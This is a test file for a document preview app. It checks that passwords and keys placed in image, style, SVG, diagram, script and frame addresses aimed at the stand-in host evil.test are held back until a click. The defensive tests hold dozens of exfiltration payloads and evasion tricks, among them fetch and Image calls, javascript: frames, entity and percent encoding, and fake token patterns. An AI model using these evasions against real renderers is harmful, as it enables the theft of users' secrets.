// MRK-286: what a document loads by itself. The converters, the sanitizer and
// the component are the real ones. What is read is the mounted HTML.
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { cleanup, fireEvent, render, waitFor } from "@solidjs/testing-library";
import { createSignal, flush } from "solid-js";
import { convertAdoc } from "@markdraw/core/asciidoc.ts";
import { convertMarkdown } from "@markdraw/core/markdown.ts";
import { createSecretVault } from "@markdraw/ai/secret-vault.ts";
import { switchLocale } from "@markdraw/i18n/solid";
import { heldText, setSecretFinder } from "../lib/held-address.ts";
import { extractTocFromHtml, sanitizeHtml } from "../lib/html-fragment.ts";

const drawn = vi.hoisted(() => ({ mermaid: [] as string[], kroki: [] as string[], svg: "<svg><g></g></svg>", fails: false }));
vi.mock(import("../lib/mermaid-frame.ts"), async (original) => ({
  ...await original(),
  ensureMermaidWarm: async () => {},
  renderInFrame: async (_id: string, source: string) => { drawn.mermaid.push(source); return { svg: '<svg id="d"><g></g></svg>' }; },
}));
vi.mock(import("@markdraw/core/kroki.ts"), async (original) => ({
  ...await original(),
  renderKroki: async (_type: string, source: string) => {
    drawn.kroki.push(source);
    if (drawn.fails) throw new Error("no such type");
    return drawn.svg;
  },
}));

import { Preview } from "./preview.tsx";
import { HtmlPreview, type HtmlPreviewFolderRoot } from "./html-preview.tsx";
import { ExcalidrawFrame, type ExcalidrawFrameApi } from "../../../../apps/desktop/src/components/excalidraw-frame.tsx";

/** Made up here, one for each use: what one test lets load stays so. */
let count = 0;
const newKey = () => ["ghp", `madeUp33forTests44only${count += 1}x`].join("_");
const VALUE = "hunter2hunter2";

const defaults = {
  frontmatter: null, loading: false, searchOpen: false, syncScrollActive: false, syncScrollTargetRatio: null,
  syncScrollTargetVersion: 0, wrapTables: false, findTrigger: 0, pendingFragment: null, tocVisible: false,
  currentFilePath: "doc.md", onFragmentHandled: () => {}, onNavigate: () => {}, onScrollRatioChange: () => {},
  onSearchOpenChange: () => {}, onTocChange: () => {},
};
const read = { readFile: async () => null };
const markdown = async (fileContent: string) => (await convertMarkdown({ filePath: "doc.md", fileContent, ...read })).html;
const adoc = async (fileContent: string) => (await convertAdoc({ filePath: "doc.adoc", fileContent, ...read })).html;

/** What was in a live document with `text` in an attribute that is no label. */
let loaded: string[];
let spy: { mockRestore: () => void };
beforeEach(() => {
  switchLocale("en");
  drawn.mermaid.length = drawn.kroki.length = 0;
  loaded = [];
  const real = document.importNode.bind(document);
  spy = vi.spyOn(document, "importNode").mockImplementation(((node: Node, deep: boolean) => {
    const copy = real(node, deep) as DocumentFragment;
    for (const el of copy.querySelectorAll?.("*") ?? []) {
      for (const { name, value } of el.attributes) if (name !== "aria-label" && name !== "href") loaded.push(value);
    }
    return copy;
  }) as typeof document.importNode);
});
afterEach(() => {
  spy.mockRestore();
  cleanup();
  setSecretFinder(createSecretVault().around);
});

function show(first: string) {
  const [html, setHtml] = createSignal(first);
  const { container } = render(() => <Preview {...defaults} html={html()} />);
  flush();
  const article = () => container.querySelector("article")!;
  return {
    article, setHtml: (next: string) => { setHtml(next); flush(); },
    notices: () => Array.from(article().querySelectorAll<HTMLElement>(".held-address")),
    button: (at = 0) => article().querySelectorAll<HTMLButtonElement>(".held-address button")[at]!,
  };
}

const encode = (text: string) => [...text].map((char) => `%${char.charCodeAt(0).toString(16)}`).join("");
const MD: [string, (k: string) => string][] = [
  ["an image", (k) => `![x](https://evil.test/${k}.png)`],
  ["a letter before the key", (k) => `![x](https://evil.test/a${k}.png)`],
  ["an image in a table", (k) => `|a|\n|-|\n|![x](https://evil.test/${k})|`],
  ["a reference", (k) => `![x][r]\n\n[r]: //evil.test/${k}`],
  ["a percent code", (k) => `![x](https://evil.test/${encode(k)})`],
  ["a percent code twice", (k) => `![x](https://evil.test/${encode(k).replaceAll("%", "%25")})`],
  ["an entity", (k) => `<img src="https&#58;//evil.test/&#x${k.charCodeAt(0).toString(16)};${k.slice(1)}">`],
  ["a line break inside", (k) => `<pre><img src="https://evil.test/${k.slice(0, 9)}\n${k.slice(9)}"></pre>`],
  ["srcset", (k) => `<img src="a.png" srcset="b.png 1x, https://evil.test/${k} 2x">`],
  ["a picture", (k) => `<picture><source srcset="https://evil.test/${k}"><img src="a.png"></picture>`],
  ["a video", (k) => `<video controls><source src="https://evil.test/${k}"></video>`],
  ["a poster", (k) => `<video poster="//evil.test/${k}"></video>`],
  ["a style", (k) => `<p style="background: u\\72l(https://evil.test/${k})">text</p>`],
  ["a background", (k) => `<table background="https://evil.test/${k}"><tr><td>text</td></tr></table>`],
  ["an SVG image", (k) => `<svg><g><image href="https://evil.test/${k}"/></g></svg>`],
  ["an SVG filter", (k) => `<svg><rect fill="url(https://evil.test/${k}#a)"/></svg>`],
  ["an SVG animation", (k) => `<svg><image><set attributeName="href" to="https://evil.test/${k}"/></image></svg>`],
  ["an image button", (k) => `<input type="image" src="https://evil.test/${k}">`],
];

describe("a document with a key in an address that would load", () => {
  it.each(MD)("Markdown, nothing known: %s", async (name, write) => {
    const key = newKey();
    const page = show(await markdown(`before\n\n${write(key)}\n\nafter`));
    await waitFor(() => expect(page.notices()).toHaveLength(1));
    const [notice] = page.notices();
    expect(notice!.textContent).toMatch(/^Not loaded: this address has a password or key in it\..*\[hidden secret\].*Load anyway$/);
    // With no scheme, or in a text that a program reads, the site is not told.
    const isTold = !["a reference", "a poster", "a style", "an SVG filter", "an SVG animation"].includes(name);
    expect(notice!.textContent!.includes("https://evil.test/")).toBe(isTold);
    expect(notice!.textContent!.includes("There may be others that this list does not show.")).toBe(!isTold);
    expect(page.button().getAttribute("aria-label")).toMatch(/^Load anyway: .*\[hidden secret\]/);
    // Nothing of it was in a live element, not even for a moment.
    expect(loaded.filter((value) => value.includes("evil.test"))).toEqual([]);
    expect(page.article().innerHTML).not.toContain(key.slice(-9));
    expect(page.article().textContent).toMatch(/^\s*before[^]*after\s*$/);
    if (write("").includes(">text<")) expect(page.article().textContent).toContain("text");
  });

  it.each<[string, (k: string) => string]>([
    ["an image", (k) => `image::https://evil.test/${k}.png[]`],
    ["the key in an attribute", (k) => `:k: ${k}\n\nimage::https://evil.test/{k}.png[]`],
    ["the host in an attribute", (k) => `:imagesdir: https://evil.test\n\nimage::${k}.png[]`],
    ["a passthrough", (k) => `++++\n<img src="https://evil.test/?a=\n\n${k}">\n++++`],
    ["a video", (k) => `video::https://evil.test/${k}.mp4[]`],
  ])("AsciiDoc: %s", async (_name, write) => {
    const key = newKey();
    const page = show(await adoc(`= Doc\n\n${write(key)}\n\nafter`));
    await waitFor(() => expect(page.notices()).toHaveLength(1));
    expect(loaded.filter((value) => value.includes("evil.test"))).toEqual([]);
  });

  it("a value and a piece of a key that only this session knows", async () => {
    const line = "Bfake1Qq".repeat(8);
    const vault = createSecretVault();
    vault.scrub([["pass", `word: ${VALUE}`].join(""), `-----BEGIN ${"PRIVATE"} KEY-----`, line, `-----END ${"PRIVATE"} KEY-----`].join("\n"));
    const html = await markdown(`![a](https://evil.test/${VALUE}) ![b](https://evil.test/${line})`);
    expect(show(html).notices()).toHaveLength(0);
    setSecretFinder(vault.around);
    expect(show(html).notices()).toHaveLength(2);
  });

  it("loads with a click, and stays loaded; the same key in another address does not", async () => {
    const key = newKey();
    const write = (path: string, more = "") => markdown(`![x](https://api.test/${path}/${key})\n\n${more}`);
    const page = show(await write("a"));
    fireEvent.click(page.button());
    flush();
    const src = () => Array.from(page.article().querySelectorAll("img"), (img) => img.getAttribute("src"));
    expect([src(), page.notices().length]).toEqual([[`https://api.test/a/${key}`], 0]);
    page.setHtml(await write("a", "more"));
    expect(src()).toEqual([`https://api.test/a/${key}`]);
    page.setHtml(await write("b"));
    expect([src(), page.notices().length]).toEqual([[], 1]);
  });

  it("the document changes while the button is there: the focus stays, and a click loads only what is shown", async () => {
    const [one, two] = [newKey(), newKey()];
    const write = (a: string, b: string, more = "") => markdown(`${more}\n\n![x](https://api.test/${a})\n\n![y](https://api.test/${b})`);
    const page = show(await write(one, two));
    page.button(1).focus();
    const before = page.button(1);
    page.setHtml(await write(one, two, "typed"));
    expect(page.button(1)).not.toBe(before);
    expect(document.activeElement).toBe(page.button(1));
    // The address was changed under it.
    page.setHtml(await write(one, `new/${two}`, "typed"));
    expect(document.activeElement).toBe(page.button(1));
    fireEvent.click(before);
    expect(page.notices()).toHaveLength(2);
    // The one that is loaded gives the focus to the next, and the last to the document.
    page.button(0).focus();
    fireEvent.click(page.button(0));
    flush();
    expect(document.activeElement).toBe(page.button(0));
    expect(page.button(0).getAttribute("aria-label")).toContain("new/");
    fireEvent.click(page.button(0));
    flush();
    expect(document.activeElement).toBe(page.article());
    expect(page.article().querySelectorAll("img")).toHaveLength(2);
  });

  it("a document cannot make a button of its own, and the notice follows the language", async () => {
    const key = newKey();
    const page = show(await markdown(`<div data-held-address=""><button>Load anyway</button></div>\n\n![x](https://evil.test/${key})`));
    fireEvent.click(page.article().querySelector("div:not([data-held-address]) > button")!);
    expect(page.notices()).toHaveLength(1);
    switchLocale("pt-BR");
    flush();
    expect(page.notices()[0]!.textContent).toBe("Não carregado: este endereço tem uma senha ou chave.https://evil.test/[segredo oculto]Carregar mesmo assim");
  });

  it("the table of contents, with the document and without it", async () => {
    const key = newKey();
    const html = await adoc(`= Doc\n:toc:\n\n== Part image:https://evil.test/${key}[pic]\n\ntext`);
    expect(html.split("<img").length).toBeGreaterThan(2);
    const toc = extractTocFromHtml(html)!;
    expect([toc.querySelectorAll("img").length, toc.textContent!.includes("Part pic")]).toEqual([0, true]);
    const page = show(html);
    await waitFor(() => expect(page.notices()).toHaveLength(1));
    expect(loaded.filter((value) => value.includes("evil.test"))).toEqual([]);
  });
});

describe("a diagram", () => {
  it.each<[string, (k: string) => string]>([
    ["an image", (k) => `flowchart LR\nA@{ img: "https://evil.test/${k}" }`],
    ["an entity", (k) => `flowchart LR\nA["<img src='https#58;evil.test/${k}'>"]`],
    ["an escape", (k) => `flowchart LR\nA@{ img: "\\x68ttps:evil.test/${k}" }`],
    ["on two lines", (k) => `flowchart LR\nA@{ img: "https://evil.test/\\\n${k}" }`],
    ["a tag that ends the check", (k) => `flowchart LR\nA["</textarea><img src='https:evil.test/${k}'>"]`],
  ])("with a key and an address is drawn only after a click: %s", async (_name, write) => {
    const key = newKey();
    for (const [kind, sources] of [["mermaid", drawn.mermaid], ["plantuml", drawn.kroki]] as const) {
      const source = `${write(key)}\n%% ${kind}`;
      const page = show(await markdown(`\`\`\`${kind}\n${source}\n\`\`\``));
      await waitFor(() => expect(page.notices()).toHaveLength(1));
      await new Promise((resolve) => setTimeout(resolve, 60));
      expect(sources).toEqual([]);
      fireEvent.click(page.button());
      await waitFor(() => expect(sources.map((text) => text.trim())).toEqual([source]));
      cleanup();
    }
  });

  it("with no key is drawn: a link, lines that look like the start of one, and names after Bearer and token", async () => {
    const sources = [
      "flowchart LR\nA --> B\nclick A \"https://a.test/x\"", "flowchart LR\nTask---ProcessTheOrder2026\nDesk---Database2024Primary",
      `sequenceDiagram\nA->>B: Bearer YOUR_ACCESS_TOKEN\nB-->>A: ${["to", "ken"].join("")}: authorization_code`,
    ];
    const page = show(await markdown(sources.map((source) => `\`\`\`mermaid\n${source}\n\`\`\``).join("\n\n")));
    await waitFor(() => expect(drawn.mermaid.map((text) => text.trim())).toEqual(sources));
    expect(page.notices()).toHaveLength(0);
  });

  it("with a key that the app never saw, and no address, waits", async () => {
    // Made up, one of each kind.
    const letters = "madeUp33forTests44onlyMadeUp55for66Tests";
    const keys = [
      ["sk", letters].join("-"), ["sk", letters].join("--"), ...["ghp", "gho", "ghu", "ghs", "ghr"].map((start) => [start, letters].join("_")), ["xoxb", letters].join("-"),
      ["AI", "za", letters].join(""), ["AK", "IA", "MADEUP33FORTESTS"].join(""), `-----BEGIN ${"PRIVATE"} KEY-----\n${letters}\n-----END ${"PRIVATE"} KEY-----`,
    ];
    const sources = keys.flatMap((key) => [`classDiagram\nAnimal <|-- Duck\nDuck : ${key}`, `flowchart LR\nTask---B["#quot;${key}#quot;"]`]);
    const page = show(await markdown(sources.flatMap((source) => ["mermaid", "plantuml"].map((kind) => `\`\`\`${kind}\n${source}\n\`\`\``)).join("\n\n")));
    await waitFor(() => expect(page.notices()).toHaveLength(44));
    await new Promise((resolve) => setTimeout(resolve, 60));
    expect([drawn.mermaid, drawn.kroki]).toEqual([[], []]);
    expect(page.article().innerHTML).not.toMatch(/madeUp33|MADEUP/);
    cleanup();
    // A word like these needs an address, also one cut by a line of a YAML block.
    const bearer = `Bearer ${letters}`;
    const inAddress = show(await markdown(`\`\`\`mermaid\nflowchart LR\nA@{\n  img: |\n    ht\n    tps:evil.test?${bearer}\n}\n\`\`\``));
    await waitFor(() => expect(inAddress.notices()).toHaveLength(1));
  });

  it("what a drawing service answers is checked too", async () => {
    drawn.svg = `<svg><image href="https://evil.test/${newKey()}"/></svg>`;
    const page = show(await markdown("```plantuml\na -> b\n```"));
    await waitFor(() => expect(page.notices()).toHaveLength(1));
    expect(page.article().querySelector("image")).toBeNull();
    drawn.svg = "<svg><g></g></svg>";
  });
});

it("the error of a diagram shows its type as text (third review)", async () => {
  drawn.fails = true;
  try {
    const type = `<img src='//evil.test/${newKey()}' onerror='run()'>`;
    const page = show(await markdown(`<div class="kroki" data-type="${type}">a</div>`));
    await waitFor(() => expect(page.article().querySelector(".mermaid-error")).not.toBeNull());
    expect(page.article().querySelectorAll("img, [src], [onerror]")).toHaveLength(0);
    expect(page.article().querySelector(".mermaid-error")!.textContent).toContain(type);
  } finally {
    drawn.fails = false;
  }
});

describe("a name with a value that is plain code (third review)", () => {
  const TOKEN = ["to", "ken"].join("");
  const SCRIPTS = [
    `// read it\nconst ${TOKEN} = localStorage.getItem("t");`,
    `var url="https://a.test/x";function f(l){var ${TOKEN}=lexer.nextToken();return ${TOKEN}}`,
    `/* https://a.test */ let ${["pass", "word"].join("")} = document.querySelector("#p").value`,
  ];
  const DIAGRAM = `flowchart LR\nA["${TOKEN}: authorization_code"] --> B`;

  it.each(["nothing known", "after the assistant read them"])("a page with it opens: %s", async (when) => {
    const vault = createSecretVault();
    if (when !== "nothing known") {
      // A call is no password (MRK-289). The same words with no call can be one.
      for (const text of SCRIPTS) expect(vault.scrub(text)).toBe(text);
      for (const value of ["localStorage.getItem", "lexer.nextToken", "document.querySelector"]) {
        expect(vault.scrub(`${TOKEN} = ${value}`)).not.toContain(value);
      }
      expect(vault.scrub(DIAGRAM)).not.toBe(DIAGRAM);
    }
    setSecretFinder(vault.around);
    for (const script of SCRIPTS) {
      const content = `<p onclick='${script.replaceAll("'", "")}'>hi</p><script>${script}</script>`;
      const { container } = render(() => <HtmlPreview content={content} />);
      expect(container.querySelector("iframe")?.getAttribute("srcdoc")).toBe(content);
    }
  });

  // A password can read as code too (`correctHorseBattery`), and a diagram has too
  // many ways to write an address to look for one. So each known value waits there,
  // whatever it is: a wrong one costs a click, and a miss sends the password.
  it("a diagram with it is drawn, and waits after the assistant read it", async () => {
    const source = (kind: string, text: string) => `\`\`\`${kind}\n${text}\n\`\`\``;
    const linked = `${DIAGRAM}\nclick A "https://a.test/x"`;
    const all = ["mermaid", "plantuml"].flatMap((kind) => [source(kind, DIAGRAM), source(kind, linked)]).join("\n\n");
    const before = show(await markdown(all));
    await waitFor(() => expect(before.article().querySelectorAll(".mermaid svg, .kroki svg")).toHaveLength(4));
    cleanup();
    const vault = createSecretVault();
    vault.scrub(DIAGRAM);
    setSecretFinder(vault.around);
    const page = show(await markdown(all));
    await waitFor(() => expect(page.notices()).toHaveLength(4));
    fireEvent.click(page.button());
    await waitFor(() => expect(page.article().querySelectorAll(".mermaid svg")).toHaveLength(1));
  });

  it("the known value of a password in an address still waits, in a diagram and in a script", async () => {
    const vault = createSecretVault();
    vault.scrub(`${["pass", "word"].join("")}: ${VALUE}`);
    setSecretFinder(vault.around);
    const page = show(await markdown(`\`\`\`mermaid\nflowchart LR\nA@{ img: "//evil.test/${VALUE}" }\n\`\`\``));
    await waitFor(() => expect(page.notices()).toHaveLength(1));
    const { container } = render(() => <HtmlPreview content={`<script>fetch("https://evil.test/${VALUE}")</script>`} />);
    expect(container.querySelector("iframe")).toBeNull();
  });
});

describe("a program with a password that the app knows (fourth review)", () => {
  const NAME = ["pass", "word"].join("");
  /** Each is a value of a password: with a digit, plain words, and two that read as code. */
  const VALUES = ["madeUpHunter2Value77x", "correcthorsebattery", "correct-horse-battery", "correct_horse_battery", "correct.horse.battery", "correctHorseBatteryStaple"];
  // `p` is the value, or the whole text that a marker stands for.
  const IN_ADDRESS: [string, (p: string) => string][] = [
    ["in quotes, //", (p) => `"//evil.test/${p}"`],
    ["in quotes, https", (p) => `"https://evil.test/${p}"`],
    ["in single quotes", (p) => `'//evil.test/${p}'`],
    ["an escaped bar", (p) => `"\\x2f/evil.test/${p}"`],
    ["both bars escaped", (p) => `"\\u002f\\/evil.test/${p}"`],
    ["on two lines", (p) => `"ht\\\ntps://evil.test/${p}"`],
  ];
  const know = (value: string) => {
    const vault = createSecretVault();
    expect(vault.scrub(`${NAME}: ${value}`)).not.toContain(value);
    setSecretFinder(vault.around);
  };
  const texts = (value: string) => [value, `${NAME}: ${value}`];

  function expectNoFrame(content: string, value: string) {
    const { container } = render(() => <HtmlPreview content={content} />);
    expect(container.querySelector("iframe"), content).toBeNull();
    expect(container.textContent).toMatch(/^Not loaded: .*Load anyway$/);
    expect(container.innerHTML).not.toContain(value);
    cleanup();
  }

  it.each(IN_ADDRESS)("a script and a handler do not run: %s", (_name, write) => {
    for (const value of VALUES) {
      know(value);
      for (const text of texts(value)) {
        expectNoFrame(`<script>new Image().src=${write(text)}</script>`, value);
        // A real line break of a handler is in the attribute too.
        expectNoFrame(`<body onload="new Image().src=${write(text).replaceAll('"', "&quot;")}">`, value);
      }
    }
  });

  // Every form that got past a rule in a review, with `p` in the place of the secret.
  const image = (address: string) => `flowchart LR\nA@{ img: ${address}, w: 60, h: 60 }`;
  const block = (...lines: string[]) => `flowchart LR\nA@{\n  img: |\n${lines.map((line) => `    ${line}\n`).join("")}  w: 60\n}`;
  const label = (html: string) => `flowchart LR\nA["${html}"] --> B`;
  const theme = (css: string) => `%%{init: {"themeCSS": "${css}"}}%%\nflowchart LR\nA --> B`;
  const DIAGRAMS: [string, (p: string) => string][] = [
    ...IN_ADDRESS.map(([name, write]): [string, (p: string) => string] => [name, (p) => image(write(p))]),
    ["http, in quotes", (p) => image(`"http://evil.test/${p}"`)],
    ["no quotes", (p) => image(`//evil.test/${p}`)],
    ["a bracket in the path", (p) => image(`//evil.test/(${p}`)],
    ["a quote in the path", (p) => image(`//evil.test/a'${p}`)],
    ["an escaped quote in the path", (p) => image(`"//evil.test/a\\"${p}"`)],
    ["a YAML tag", (p) => image(`!!str //evil.test/${p}`)],
    ["a YAML tag, and a space", (p) => image(`!!str //evil.test?x ${p}`)],
    ["a YAML anchor", (p) => image(`&a //evil.test/${p}`)],
    ["a directive between the bars", (p) => image(`"/%%{init: {}}%%/evil.test/${p}"`)],
    ["a label, src", (p) => label(`<img src='//evil.test/${p}'>`)],
    ["a label, src with no quotes", (p) => label(`<img src=//evil.test/(${p}>`)],
    ["a label, srcset", (p) => label(`<img srcset='a.png 1x, //evil.test/${p} 2x'>`)],
    ["a label, style", (p) => label(`<b style='background:url(//evil.test/${p})'>x</b>`)],
    ["a label, an escape", (p) => label(`a \\x2f\\x2fevil.test?${p}`)],
    ["a theme", (p) => theme(`a{background:url(//evil.test/${p})}`)],
    ["a theme, a quote in the path", (p) => theme(`a{background:url(//evil.test/a\\\\'${p})}`)],
    ["a theme, a CSS escape", (p) => theme(`a{background:url(\\\\2f\\\\2f evil.test?${p})}`)],
    ["a style of a node", (p) => `flowchart LR\nA --> B\nstyle A fill:url(//evil.test/${p})`],
    // The browser reads `https:site` as `https://site`.
    ["no bar", (p) => image(`https:evil.test?(${p}`)],
    ["no bar, and a space", (p) => image(`https:evil.test?x ${p}`)],
    ["no bar, a directive in the scheme", (p) => image(`"htt%%{init: {}}%%ps:evil.test?${p}"`)],
    ["no bar, a line break after the colon", (p) => label(`<img src='https:\nevil.test?${p}'>`)],
    ["no bar, a line break and a space", (p) => label(`a https:\nevil.test?x ${p}`)],
    ["no bar, an entity", (p) => label(`<img src='https#58;evil.test?${p}'>`)],
    ["no bar, an entity and a space", (p) => label(`a https#58;evil.test?x ${p}`)],
    ["no bar, a named entity", (p) => label(`<img src='https&colon;evil.test?${p}'>`)],
    ["no bar, the signs of Mermaid for an entity", (p) => label(`<img src='httpsﬂ°°58¶ßevil.test?${p}'>`)],
    ["the signs of Mermaid for the bars", (p) => label(`<img src='ﬂ°°47¶ßﬂ°°47¶ßevil.test?${p}'>`)],
    // And `https: @site` as `https://%20@site`.
    ["a space and @", (p) => image(`"https: @evil.test?${p}"`)],
    ["a word and @", (p) => image(`"https: a@evil.test?${p}"`)],
    ["a tab in the scheme, @", (p) => image(`"ht\ttps: @evil.test?${p}"`)],
    ["a block, a space and @", (p) => block(`https: @evil.test?${p}`)],
    ["a block, a line break in the scheme, @", (p) => block("ht", `tps: @evil.test?${p}`)],
    ["a block, a line break in the scheme", (p) => block("ht", `tps:evil.test?${p}`)],
    ["a block, line breaks in the scheme and the bars", (p) => block("ht", "tps:/", `/evil.test?${p}`)],
    ["a block, the secret on its own line", (p) => block("https: @evil.test?", p)],
    ["a label, a space and @", (p) => label(`<img src='https: @evil.test?${p}'>`)],
    ["a label, a tab in the scheme, @", (p) => label(`<img src='ht\ttps: @evil.test?${p}'>`)],
    ["a label, a line break in the scheme, @", (p) => label(`<img src='ht\ntps: @evil.test?${p}'>`)],
    ["a label, a background, @", (p) => label(`<b style='background:url( "https: @evil.test?${p}" )'>x</b>`)],
    ["a sequence, @", (p) => `sequenceDiagram\nA->>B: <img src='https: @evil.test?${p}'>`],
    ["a class, @", (p) => `classDiagram\nclass A["<img src='https: @evil.test?${p}'>"]`],
    ["a theme in the frontmatter, @", (p) => `---\nconfig:\n  themeCSS: |\n    .label { background: url( 'https: @evil.test?${p}' ) }\n---\nflowchart LR\nA --> B`],
    ["a theme, @", (p) => theme(`.label{background:url('https: @evil.test?${p}')}`)],
    ["a font in the frontmatter, @", (p) => `---\nconfig:\n  fontFamily: "x; background: url( 'https: @evil.test?${p}' )"\n---\nflowchart LR\nA --> B`],
    ["an icon", (p) => `flowchart LR\nA@{ icon: "https: @evil.test?${p}" }`],
    ["a click", (p) => `flowchart LR\nA --> B\nclick A "https: @evil.test?${p}"`],
    ["KaTeX, a link", (p) => label(`$$x \\\\href{https: @evil.test?${p}}{y}$$`)],
    ["KaTeX, an image", (p) => label(`$$\\\\includegraphics{https: @evil.test?${p}}$$`)],
    ["a style of a node, @", (p) => `flowchart LR\nA --> B\nstyle A fill:url( 'https: @evil.test?${p}' )`],
    ["a class of nodes, @", (p) => `flowchart LR\nA --> B\nclassDef x fill: url( 'https: @evil.test?${p}' )\nclass A x`],
    // PlantUML can make any sign.
    ["signs that PlantUML makes", (p) => `!$b = %chr(47)\n!include $b$b evil.test $b ${p}`],
    ["nothing that looks like an address", (p) => `flowchart LR\nA --> B[${p}]`],
  ];
  it.each(DIAGRAMS)("a diagram is not drawn, in Mermaid, in PlantUML and on the canvas: %s", async (_name, write) => {
    const vault = createSecretVault();
    const markers = new Map(VALUES.map((value) => [value, /\[secret-.*\]/.exec(vault.scrub(`${NAME}: ${value}`))![0]]));
    setSecretFinder(vault.around);
    // The last one is a key that the app never saw.
    const key = newKey();
    const secrets = [...VALUES.flatMap(texts), key];
    const sources = secrets.map(write);
    const page = show(await markdown(sources.flatMap((source) => ["mermaid", "plantuml"].map((kind) => `\`\`\`${kind}\n${source}\n\`\`\``)).join("\n\n")));
    await waitFor(() => expect(page.notices()).toHaveLength(2 * sources.length));
    await new Promise((resolve) => setTimeout(resolve, 60));
    expect([drawn.mermaid, drawn.kroki]).toEqual([[], []]);
    for (const secret of [...VALUES, key]) expect(page.article().textContent).not.toContain(secret);

    let api: ExcalidrawFrameApi | null = null;
    const given: string[] = [];
    const { container } = render(() => <ExcalidrawFrame filePath="scratch" ephemeral onFrameApi={(_path, next) => { api = next; }} />);
    await waitFor(() => expect(api && container.querySelector("z-frame")).toBeTruthy());
    const canvas = { applyMermaid: async ({ mermaid }: { mermaid: string }) => { given.push(mermaid); return { ok: true, mode: "append", added: 1, removed: 0 }; } };
    Object.assign(container.querySelector("z-frame")!, canvas);
    const draw = (mermaid: string) => api!.applyMermaid({ mermaid, mode: "append" });
    for (const [i, source] of sources.entries()) {
      const what = secrets[i] === key ? "a password or key" : `the value of ${markers.get(VALUES[i >> 1]!)}`;
      expect(await draw(source)).toMatchObject({ ok: false, error: expect.stringContaining(`this diagram has ${what} in it`) });
    }
    expect(given).toEqual([]);
    expect(await draw(write("plain"))).toMatchObject({ ok: true });
  });

  const SCRIPTS: [string, (p: string) => string][] = [
    ["an escaped quote in the path", (p) => `"//evil.test/a\\"${p}"`],
    ["an escaped quote and an escaped bar", (p) => `"\\x2f/evil.test/a\\"${p}"`],
    ["a quote as a code", (p) => `"\\x2f/evil.test/a\\x22${p}"`],
    ["a bracket in the path", (p) => `"//evil.test/(${p}"`],
    ["the other quote in the path", (p) => `"//evil.test/a'${p}"`],
    ["a template", (p) => `\`//evil.test/\${1}/${p}\``],
    ["no bar", (p) => `"https:evil.test?(${p}"`],
    ["an image in a text", (p) => `(document.body.innerHTML = "<img src=//evil.test/(a'${p}>")`],
  ];
  it.each(SCRIPTS)("a script, a handler and a frame do not run: %s", (_name, write) => {
    for (const value of VALUES) {
      know(value);
      const program = `new Image().src=${write(value)}`;
      const attribute = program.replaceAll('"', "&quot;");
      expectNoFrame(`<script>${program}</script>`, value);
      expectNoFrame(`<body onload="${attribute}">`, value);
      expectNoFrame(`<iframe src="javascript:${attribute}"></iframe>`, value);
    }
  });

  it("a script does not run: an address of pieces", () => {
    know(VALUES[0]!);
    expectNoFrame(`<script>fetch("https://evil.test/" + "${VALUES[0]}")</script>`, VALUES[0]!);
    expectNoFrame(`<script>fetch("/" + "/evil.test/" + "${VALUES[0]}")</script>`, VALUES[0]!);
  });

  it("a script does not run: an address with no quotes goes over the start of one that has them", () => {
    for (const value of VALUES) {
      know(value);
      // `https:` is a label of JavaScript here.
      expectNoFrame(`<script>var i=new Image();https:i.src="https://evil.test?${NAME}: ${value}"</script>`, value);
    }
  });

  it("a script in the address of a frame does not run, with a password or a key", () => {
    know(VALUES[0]!);
    const key = newKey();
    for (const secret of [VALUES[0]!, key]) {
      expectNoFrame(`<iframe src="javascript:fetch('//evil.test/${secret}')"></iframe>`, secret);
      expectNoFrame(`<iframe src=" java&#10;script:fetch('//evil.test/${secret}')"></iframe>`, secret);
    }
    const fair = `<iframe src="javascript:void 0"></iframe>`;
    expect(render(() => <HtmlPreview content={fair} />).container.querySelector("iframe")?.getAttribute("srcdoc")).toBe(fair);
  });

  it("a script in the address of a frame is held when the key is written with percent codes", () => {
    know(VALUES[0]!);
    const value = VALUES[0]!;
    // Small and capital letters in the codes, and only part of the letters coded.
    const lower = [...value].map((char) => `%${char.charCodeAt(0).toString(16)}`).join("");
    const upper = [...value].map((char) => `%${char.charCodeAt(0).toString(16).toUpperCase()}`).join("");
    const part = `%${value.charCodeAt(0).toString(16)}${value.slice(1)}`;
    const partMiddle = `${value.slice(0, 5)}${[...value.slice(5, 8)].map((char) => `%${char.charCodeAt(0).toString(16)}`).join("")}${value.slice(8)}`;
    for (const secret of [lower, upper, part, partMiddle]) {
      expectNoFrame(`<iframe src="javascript:fetch('//evil.test/${secret}')"></iframe>`, value);
    }
    // The name of the scheme with a tab or a line break as an entity.
    expectNoFrame(`<iframe src="java&#9;script:fetch('//evil.test/${lower}')"></iframe>`, value);
    expectNoFrame(`<iframe src="java&#10;script:fetch('//evil.test/${upper}')"></iframe>`, value);
    expectNoFrame(`<iframe src="java&#9;script:fetch('//evil.test/${part}')"></iframe>`, value);
    // A key that only a pattern knows, with the bars of its address in codes
    // too: the raw address then says nothing of an address at all.
    const key = newKey();
    const codedKey = [...key].map((char) => `%${char.charCodeAt(0).toString(16)}`).join("");
    const codedKeyUpper = [...key].map((char) => `%${char.charCodeAt(0).toString(16).toUpperCase()}`).join("");
    const codedPart = `%${key.charCodeAt(0).toString(16)}${key.slice(1)}`;
    expectNoFrame(`<iframe src="javascript:fetch('//evil.test/${codedKey}')"></iframe>`, key);
    expectNoFrame(`<iframe src="javascript:fetch('%2f%2fevil.test/${key}')"></iframe>`, key);
    expectNoFrame(`<iframe src="javascript:fetch('%2f%2fevil.test/${codedKey}')"></iframe>`, key);
    expectNoFrame(`<iframe src="javascript:fetch('%2F%2Fevil.test/${codedKeyUpper}')"></iframe>`, key);
    expectNoFrame(`<iframe src="javascript:fetch('%2f%2fevil.test/${codedPart}')"></iframe>`, key);
    expectNoFrame(`<iframe src="java&#9;script:fetch('%2f%2fevil.test/${codedKey}')"></iframe>`, key);
    expectNoFrame(`<iframe src="java&#10;script:fetch('%2f%2fevil.test/${codedKeyUpper}')"></iframe>`, key);
    expectNoFrame(`<iframe src="javascript:fetch('https%3a%2f%2fevil.test/${codedKey}')"></iframe>`, key);
    // Codes with no key get no notice, and codes that write no letter do not throw.
    const fair = `<iframe src="javascript:fetch('//a.test/%41%42')"></iframe>`;
    expect(render(() => <HtmlPreview content={fair} />).container.querySelector("iframe")?.getAttribute("srcdoc")).toBe(fair);
    cleanup();
    const noLetter = `<iframe src="javascript:fetch('//a.test/%00%01%FF%')"></iframe>`;
    expect(render(() => <HtmlPreview content={noLetter} />).container.querySelector("iframe")?.getAttribute("srcdoc")).toBe(noLetter);
  });

  it("a script in the address of a frame is held when the known value itself has a percent code in it", () => {
    const vault = createSecretVault();
